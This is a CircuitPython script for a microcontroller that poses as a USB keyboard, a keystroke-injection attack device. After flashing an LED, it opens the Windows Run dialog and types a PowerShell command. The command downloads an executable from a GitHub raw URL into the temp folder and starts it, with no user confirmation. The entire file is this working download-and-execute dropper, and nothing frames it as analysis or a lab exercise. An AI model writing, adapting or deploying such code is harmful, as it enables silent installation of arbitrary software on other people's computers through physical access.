import board
import digitalio
import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keycode import Keycode
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS

red_led = digitalio.DigitalInOut(board.GP15)
red_led.direction = digitalio.Direction.OUTPUT

def strobe_flash():
    red_led.value = True
    time.sleep(0.02)
    red_led.value = False
    time.sleep(0.02)

kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

time.sleep(1)

try:
    for _ in range(3):
        strobe_flash()

    kbd.send(Keycode.WINDOWS, Keycode.R)
    time.sleep(0.3)

    kbd.send(Keycode.LEFT_CONTROL, Keycode.A)
    time.sleep(0.1)

    kbd.send(Keycode.BACKSPACE)
    time.sleep(0.1)

    powershell_command = (
        'powershell -Command "Invoke-WebRequest '
        '\'https://github.com/dearthrov/flfss/raw/refs/heads/main/file.exe\' -OutFile $env:TEMP\\file.exe; '
        'Start-Process $env:TEMP\\file.exe"'
    )
    layout.write(powershell_command)
    time.sleep(0.1)

    kbd.send(Keycode.ENTER)

    for _ in range(5):
        strobe_flash()

except Exception:
    red_led.value = False

red_led.value = False
